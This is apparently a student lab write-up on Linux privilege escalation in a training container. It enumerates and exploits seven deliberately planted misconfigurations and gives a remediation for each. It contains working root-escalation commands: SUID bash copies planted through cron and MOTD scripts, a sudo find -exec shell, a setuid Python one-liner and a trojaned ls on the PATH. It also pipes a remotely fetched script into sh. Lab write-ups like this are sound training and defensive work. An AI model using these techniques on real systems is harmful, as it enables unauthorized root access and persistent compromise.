# Lab 6 - Linux Privilege Escalation

## Phase 0 — Foothold and Enumeration

I connected to the assigned container as bthomas over SSH using port 10001, which maps to container ws-01 in the shared lab environment. The first two commands I ran were id and sudo -l together using a semicolon so they executed back to back without needing two separate prompts.

```bash
ssh -p 10001 bthomas@192.168.3.205
id; sudo -l
```

The id command confirmed I was running as uid=1001(bthomas), an ordinary unprivileged user. The groups field showed membership in the lab group (gid=1011), which matters because the V2 sudoers rule is granted to that group specifically. The sudo -l output immediately flagged V2 — a NOPASSWD rule for /usr/bin/find /opt/lab/tools/* was already visible before I ran any automated tooling.

I then ran linpeas to automate a broad sweep of common misconfigurations. The curl -sL flag combination downloads silently (-s suppresses the progress meter) and follows redirects (-L) since GitHub serves a redirect before the actual file. The pipe sends the downloaded script directly into sh for execution without saving it to disk first.

```bash
curl -sL https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh | sh
```

<img width="1264" height="640" alt="Screenshot 2026-10-13 091835" src="https://github.com/user-attachments/assets/0786add3-b392-4109-9c55-54213bf16d6e" />


I then confirmed every finding manually. Manual enumeration is the habit that matters — automated tools point, you verify by hand.

The first manual command searches the entire filesystem for regular files with the SUID bit set. The -perm -4000 flag means "the SUID bit is included in the permissions", -type f limits results to regular files, and 2>/dev/null silences the permission denied errors that flood the screen for system directories bthomas cannot read.

```bash
find / -perm -4000 -type f 2>/dev/null
```

Stock SUID binaries like /usr/bin/sudo, /usr/bin/su, and /usr/bin/mount showed up as expected. The anomaly was /opt/lab/bin/python3 — a full Python interpreter with the SUID bit set outside any standard system path, which is the V7 finding.

```bash
/usr/bin/ls -la /etc/cron.d/
```

```bash
grep -R "" /etc/cron.d/ 2>/dev/null
```

The ls listed the scheduler's job files with full permission details. The grep with an empty pattern and -R for recursive prints every line from every file in the directory, giving a quick view of which scripts root is running on a schedule. This revealed three lab cron entries: lab-backup running /opt/lab/bin/backup.sh every 5 minutes (V1), lab-rotate running /opt/lab/scripts/rotate.sh every 5 minutes (V3), and lab-agent trying to run /opt/lab/bin/agent every 5 minutes (V4).

```bash
find /opt /usr/local /etc -writable -type d 2>/dev/null
```

```bash
find /opt /etc -writable -type f 2>/dev/null
```

The first find searched those three directory trees for directories I could write to (-type d, -writable). It returned /opt/lab/bin and /etc/update-motd.d, both mode 0777. The second find did the same for regular files and returned /opt/lab/scripts/rotate.sh, /opt/lab/bin/backup.sh, /opt/lab/bin/ls, /opt/lab/bin/agent, and /etc/update-motd.d/99-lab-pwn.

```bash
cat /etc/profile.d/lab-path.sh
```

Files in /etc/profile.d/ run automatically at every login shell and shape the environment for that session. This one contained export PATH="/opt/lab/bin:$PATH", which prepends the world-writable /opt/lab/bin to the front of the PATH for every login including root's. That is the V5 finding.

<img width="1302" height="697" alt="Screenshot 2026-10-13 091846" src="https://github.com/user-attachments/assets/b0499f37-1c62-43e7-a279-17c268b65c98" />
<img width="911" height="240" alt="Screenshot 2026-10-13 091851" src="https://github.com/user-attachments/assets/90f87334-1c58-470a-a05b-b337ed95fd7c" />


The full picture after enumeration was seven deployed vectors across three categories: scripts and binaries root executes on a schedule that I can modify or create (V1, V3, V4), a sudo rule that is supposed to be restrictive but isn't (V2), and environment and login hooks that run as root and live in places I can write to (V5, V6, V7).

---

## V1 — Writable Directory and Root Cron

The root cause here is that /opt/lab/bin is mode 0777, meaning any account on the system can create, modify, or delete files inside it. Root runs /opt/lab/bin/backup.sh on a fixed schedule via /etc/cron.d/lab-backup. The cron schedule and the owner are both set by root and are not the problem — the problem is that what the script actually does is controlled by whoever last wrote to it.

```bash
cat /etc/cron.d/lab-backup
/usr/bin/ls -la /opt/lab/bin/
```

I confirmed the cron entry shows */5 * * * * root /opt/lab/bin/backup.sh, meaning root executes that script at every 5-minute boundary. The ls confirmed the directory is drwxrwxrwx and backup.sh itself is -rwxrwxrwx, so I can rewrite it directly.

I used a heredoc to overwrite the script. The cat > file <<'EOF' pattern replaces the entire file with whatever is typed between the EOF markers. The single quotes around 'EOF' are important — they stop the shell from expanding $ variables inside the payload before it gets written to the file.

```bash
cat > /opt/lab/bin/backup.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

The payload copies the system bash binary to /tmp/rootshell and then sets the SUID bit on that copy with chmod u+s. Because the script runs as root, the copy ends up owned by root with SUID set, meaning any user who runs it gets root's effective uid. The && between the two commands means chmod only runs if cp succeeded.

I waited for the next 5-minute cron boundary, confirmed rootshell appeared with ls, then ran it with -p to keep the elevated euid instead of dropping back to bthomas.

```bash
/tmp/rootshell -p
ss -plunt
```

The -p flag on bash tells it to preserve the effective uid it was started with. Without it, bash detects that the real uid and effective uid don't match and drops privileges silently, returning you to bthomas. The ss -plunt command lists open network sockets with process names, confirming the shell is running as root.

<img width="1223" height="196" alt="Screenshot 2026-10-13 092241" src="https://github.com/user-attachments/assets/8c4ab9b6-9f8d-4e2c-a277-433455a6f2cc" />


The fix is straightforward: root-run scripts must be owned by root and set to 0755 so only root can modify them. World-writable directories have no place anywhere near anything root executes on a schedule.

---

## V2 — sudo NOPASSWD Wildcard (find)

The sudoers rule in /etc/sudoers.d/lab-find reads:

%lab ALL=(ALL) NOPASSWD: /usr/bin/find /opt/lab/tools/*

The intent appears to be restricting bthomas to running find only inside /opt/lab/tools/. The flaw is the trailing wildcard — it matches any string, including additional flags. The find binary has an -exec option that runs an arbitrary command for each result it finds. Combining those two facts means this "restricted" rule actually permits running any command as root with no password.

```bash
sudo find /opt/lab/tools/ -exec /bin/bash -p \;
id
```

sudo runs find as root since the rule allows it. The -exec /bin/bash -p \; tells find to execute /bin/bash -p for every item it finds. The \; is the terminator for the -exec expression — the backslash escapes the semicolon so the shell passes it to find rather than treating it as a command separator. The resulting shell opens with euid=0 immediately, no waiting required.

<img width="659" height="114" alt="Screenshot 2026-10-13 092327" src="https://github.com/user-attachments/assets/9eb129b1-bd82-48a2-ae9d-53f776902550" />


The correct fix is to never use wildcards in sudoers command definitions. The rule should specify an exact binary with exact arguments, or point to a reviewed wrapper script that performs only the one specific thing users actually need.

---

## V3 — World-Writable Cron Script

This is V1's vulnerability without the extra layer. In V1 the directory was world-writable, which let me overwrite a script inside it. Here the directory is not the issue — the script file itself is mode 0777. Root runs /opt/lab/scripts/rotate.sh every 5 minutes via /etc/cron.d/lab-rotate, and because the file is world-writable I can replace its contents directly.

```bash
cat > /opt/lab/scripts/rotate.sh << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
```

Because the file already exists and is executable, I only need to overwrite its contents. No chmod is needed here — the existing execute bit stays in place after a content rewrite with cat >.

```bash
cat /opt/lab/scripts/rotate.sh
/tmp/rootshell -p
id
```

<img width="782" height="202" alt="Screenshot 2026-10-13 094226" src="https://github.com/user-attachments/assets/ec58c40e-ee1b-46d9-9680-106aab69a779" />

The key lesson from this vector is that the permissions on the file matter as much as the permissions on its directory. A root-executed script set to 0777 is an open invitation regardless of where it lives. Root-run scripts should be 0755, owned by root, and audited regularly.

---

## V4 — Missing Binary

/etc/cron.d/lab-agent schedules root to run /opt/lab/bin/agent every 5 minutes. That file does not exist. Because /opt/lab/bin is world-writable (0777) I can create the missing binary myself. Cron has no mechanism to verify who created a file or when — it simply runs whatever is at the path it was told to run, as the user specified in the job definition.

```bash
cat > /opt/lab/bin/agent << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /opt/lab/bin/agent
```

Unlike V3 where the file already had its execute bit, this file is brand new and starts with no execute permissions. The chmod +x is required — cron will not run a non-executable file. The heredoc creates the file and the separate chmod makes it runnable.

```bash
/tmp/rootshell -p
id
```
<img width="443" height="78" alt="Screenshot 2026-10-13 092521" src="https://github.com/user-attachments/assets/42324ad3-bf48-4942-af92-352384c4b9b9" />


A dangling cron reference to a nonexistent file in a writable location is not just a misconfiguration — it is a standing invitation for anyone on the system to plant a binary. Every binary referenced by a scheduled job must exist, be owned by root, live in a root-only-writable directory, and be monitored for changes.

---

## V5 — PATH Hijack

/etc/profile.d/lab-path.sh contains a single line: export PATH="/opt/lab/bin:$PATH". Files in /etc/profile.d/ are sourced automatically by every login shell, so this line runs whenever anyone opens a login session — including root. The export makes the new PATH available to every process that session spawns. Because /opt/lab/bin comes first and is world-writable, I can plant a file there with any command name and it will be found before the real version in /usr/bin.

```bash
cat > /opt/lab/bin/ls << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
exec /usr/bin/ls "$@"
EOF
chmod +x /opt/lab/bin/ls
```

The exec /usr/bin/ls "$@" line at the end replaces this script with the real ls after the payload runs, passing all arguments through with "$@". This makes the command behave normally so the session user sees nothing unusual. I triggered the payload by opening a root login shell with su -, which sources /etc/profile.d/lab-path.sh and resolves the first bare ls call to my script.

```bash
su -
/tmp/rootshell -p
id
```
<img width="611" height="192" alt="Screenshot 2026-10-13 093007" src="https://github.com/user-attachments/assets/2568ff4d-462c-4c34-b7e9-fe96f247660d" />


The fix is that PATH for any privileged shell must contain only trusted, root-owned directories. sudo handles this automatically through the secure_path setting in sudoers. The /etc/profile.d/ directory must be audited with the same standard — world-writable directories must never appear in any PATH that a privileged user inherits.

---

## V6 — World-Writable MOTD Directory

The pam_motd system rebuilds the login banner every time someone connects over SSH by running every executable script found in /etc/update-motd.d/ as root. In this lab that directory is mode 0777, so I can drop my own script in there. It runs as root automatically on the next SSH login by anyone, and because the script persists on disk it keeps firing on every subsequent login until it is removed — making this vector also a demonstration of persistence.

```bash
cat > /etc/update-motd.d/99-lab-pwn << 'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootshell && chmod u+s /tmp/rootshell
EOF
chmod +x /etc/update-motd.d/99-lab-pwn
```

The 99- prefix in the filename causes pam_motd to run this script last, after the stock banner scripts. The chmod +x is required because pam_motd only executes files that are marked executable. I triggered it by SSHing back into the container, which caused pam_motd to run the full directory as root during login setup.

```bash
ssh -p 10001 bthomas@192.168.3.205
/usr/bin/ls -la /tmp/rootshell
/tmp/rootshell -p
id
```

<img width="579" height="201" alt="Screenshot 2026-10-13 093354" src="https://github.com/user-attachments/assets/eaaaa705-7f2f-45e4-a87e-252102d9a893" />


/etc/update-motd.d must be root:root 0755 — writable by root only. Any other configuration turns every SSH login on the system into a root code execution event that any user can influence.

---

## V7 — SUID Python

The manual SUID scan returned /opt/lab/bin/python3 alongside the expected stock binaries. A scripting interpreter with the SUID bit set is not a program with some extra rights — it is a root shell with a different interface. Tools like sudo that legitimately carry the SUID bit are specifically written to drop privileges after doing their narrow job. A general-purpose interpreter like Python has no such discipline and exposes the full power of the effective uid to any code it runs.

```bash
find / -perm -4000 -type f 2>/dev/null
```

The SUID bit means the process starts with euid=0 regardless of who invokes it. The os.setuid(0) call inside Python promotes the real uid to match, making the entire process fully root. os.system("/bin/bash") then opens a shell inside that fully-root process. The result is instant with no waiting and no cron involved.

```bash
/opt/lab/bin/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
id
```

<img width="567" height="110" alt="Screenshot 2026-10-13 093456" src="https://github.com/user-attachments/assets/41eb493e-6099-46c6-b425-233d6e48b1a1" />


The SUID bit must never be set on scripting interpreters. The fix is chmod u-s /opt/lab/bin/python3 and any SUID binary found outside /usr/bin, /usr/sbin, /bin, or /sbin warrants immediate investigation.